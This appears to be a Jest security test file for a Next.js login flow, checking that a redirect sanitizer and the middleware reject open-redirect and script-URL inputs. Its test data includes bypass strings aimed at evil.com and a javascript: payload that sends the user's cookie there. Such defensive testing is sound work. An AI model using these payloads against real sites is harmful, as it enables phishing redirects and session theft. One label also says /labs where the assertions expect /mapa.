/**
 * @jest-environment node
 */
/**
 * SECURITY TEST SUITE — Open Redirect Prevention
 *
 * The login page reads ?redirect=... from the URL after authentication.
 * Without validation, an attacker can craft:
 *   /login?redirect=https://evil.com
 * and the user gets sent to an external site after login.
 *
 * These tests verify that sanitizeRedirect() protects against this.
 */


import { sanitizeRedirect } from '@/lib/utils';
import { NextRequest } from 'next/server';
import { middleware } from '@/middleware';

// ─────────────────────────────────────────────────────────────────────────────
// sanitizeRedirect — core protection function
// ─────────────────────────────────────────────────────────────────────────────
describe('Open Redirect — sanitizeRedirect()', () => {
  // ── SAFE paths (should pass through) ───────────────────────────────────
  describe('SAFE paths — allowed', () => {
    it.each([
      '/labs',
      '/dashboard',
      '/profile',
      '/ranking',
      '/admin/users',
      '/labs/some-uuid-here',
    ])('allows "%s"', (path) => {
      expect(sanitizeRedirect(path)).toBe(path);
    });
  });

  // ── DANGEROUS external URLs ──────────────────────────────────────────────
  describe('DANGEROUS paths — blocked → falls back to /labs', () => {
    it.each([
      'http://evil.com',
      'https://evil.com/steal-session',
      'https://evil.com?token=steal',
      'HTTP://EVIL.COM',
    ])('blocks external URL "%s"', (url) => {
      expect(sanitizeRedirect(url)).toBe('/mapa');
    });

    it('blocks protocol-relative URL //', () => {
      expect(sanitizeRedirect('//evil.com')).toBe('/mapa');
    });

    it('blocks \\\\evil.com (backslash bypass)', () => {
      expect(sanitizeRedirect('\\\\evil.com')).toBe('/mapa');
    });

    it('blocks javascript: protocol (lowercase)', () => {
      expect(sanitizeRedirect('javascript:alert(1)')).toBe('/mapa');
    });

    it('blocks JAVASCRIPT: protocol (uppercase)', () => {
      expect(sanitizeRedirect('JAVASCRIPT:alert(document.cookie)')).toBe('/mapa');
    });

    it('blocks javascript: with whitespace prefix', () => {
      expect(sanitizeRedirect('  javascript:alert(1)')).toBe('/mapa');
    });

    it('blocks data: URI', () => {
      expect(sanitizeRedirect('data:text/html,<h1>XSS</h1>')).toBe('/mapa');
    });

    it('blocks vbscript: (old IE vector)', () => {
      expect(sanitizeRedirect('vbscript:msgbox(1)')).toBe('/mapa');
    });

    it('returns /mapa for empty string', () => {
      expect(sanitizeRedirect('')).toBe('/mapa');
    });

    it('returns /mapa for null', () => {
      expect(sanitizeRedirect(null as any)).toBe('/mapa');
    });
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Middleware — redirect param is set from pathname (server-controlled)
// ─────────────────────────────────────────────────────────────────────────────
describe('Open Redirect — middleware redirect param', () => {
  function makeRequest(pathname: string): NextRequest {
    return new NextRequest(`http://localhost${pathname}`, { headers: new Headers() });
  }

  it('redirect param is always the request pathname (not user-supplied)', async () => {
    const req = makeRequest('/labs');
    const res = await middleware(req);
    const location = res.headers.get('location') ?? '';
    const redirected = new URL(location);
    const param = redirected.searchParams.get('redirect');

    // The param should be the path the user was trying to visit
    expect(param).toBe('/labs');
    // It should NEVER be an external URL
    expect(param).not.toMatch(/^https?:\/\//);
  });

  it('redirect param starts with /', async () => {
    const req = makeRequest('/admin/users');
    const res = await middleware(req);
    const location = res.headers.get('location') ?? '';
    const redirected = new URL(location);
    const param = redirected.searchParams.get('redirect');
    expect(param).toMatch(/^\//);
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Integration: login page redirect with sanitization
// ─────────────────────────────────────────────────────────────────────────────
describe('Open Redirect — end-to-end login redirect', () => {
  it('sanitizeRedirect returns /mapa for external URL from query param', () => {
    // Simulates what happens in the login page:
    // const redirectParam = searchParams.get('redirect');  // "https://evil.com"
    // const destination = sanitizeRedirect(redirectParam);
    const attackerUrl = 'https://evil.com/phishing';
    const destination = sanitizeRedirect(attackerUrl);
    expect(destination).toBe('/mapa');
    expect(destination).not.toBe(attackerUrl);
  });

  it('sanitizeRedirect returns /mapa for javascript: from query param', () => {
    const payload = 'javascript:document.location="https://evil.com?c="+document.cookie';
    const destination = sanitizeRedirect(payload);
    expect(destination).toBe('/mapa');
  });

  it('valid /profile redirect passes through correctly', () => {
    const destination = sanitizeRedirect('/profile');
    expect(destination).toBe('/profile');
  });
});

describe('Open Redirect — backslash and control-character bypasses', () => {
  const cases = [
    '/\\evil.com',
    '/\\/evil.com',
    '/\t/evil.com',
    '/\n/evil.com',
    '/\r/evil.com',
    '/ /evil.com',
    '/ok\\path',
  ];
  it.each(cases)('rejects %j', (input) => {
    expect(sanitizeRedirect(input)).toBe('/mapa');
  });
  it('still allows a normal path with a query string', () => {
    expect(sanitizeRedirect('/retos/abc?x=1')).toBe('/retos/abc?x=1');
  });
});
